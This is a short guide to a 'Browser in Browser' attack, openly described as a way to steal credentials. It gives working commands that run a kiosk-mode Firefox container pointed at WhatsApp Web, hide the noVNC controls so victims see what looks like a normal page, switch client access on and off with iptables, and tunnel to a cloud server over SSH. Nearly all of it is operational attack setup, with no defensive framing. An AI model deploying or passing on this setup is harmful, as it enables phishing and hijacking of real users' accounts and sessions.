# Browser in Browser Attack, BitB

This is an attack that allows me to run a browser inside an existing webpage to steal credentials.

## Launch the Firefox Docker container using the command below:

```
docker run -d \
--name=firefox-kiosk \
-p 80:5800 \
-e FF_OPEN_URL="https://web.whatsapp.com" \
-e FF_KIOSK=1 \
-v ~/firefox_data:/config:rw \
--shm-size 2g \
jlesage/firefox
```

Find out more about the Docker container for Firefox at: https://github.com/jlesage/docker-firefox

## To remove the left setting menu, run:
docker exec firefox-kiosk sed -i 's/<\/head>/<style>#noVNC_control_bar, #noVNC_control_bar_handle, .noVNC_panel { display: none !important; }<\/style><\/head>/' /opt/noVNC/index.html


## To block all incoming connections from the client computer, run:
```
iptables -I DOCKER-USER ! -i lo -p tcp --dport 5800 -j DROP
```

## To reinstall access for clients, run:
```
iptables -D DOCKER-USER ! -i lo -p tcp --dport 5800 -j DROP
```

## Set up out tunnel between our local computer and server on the cloud:
```
ssh -L 8080:localhost:80 root@<SERVER_IP_ADDRESS>
```
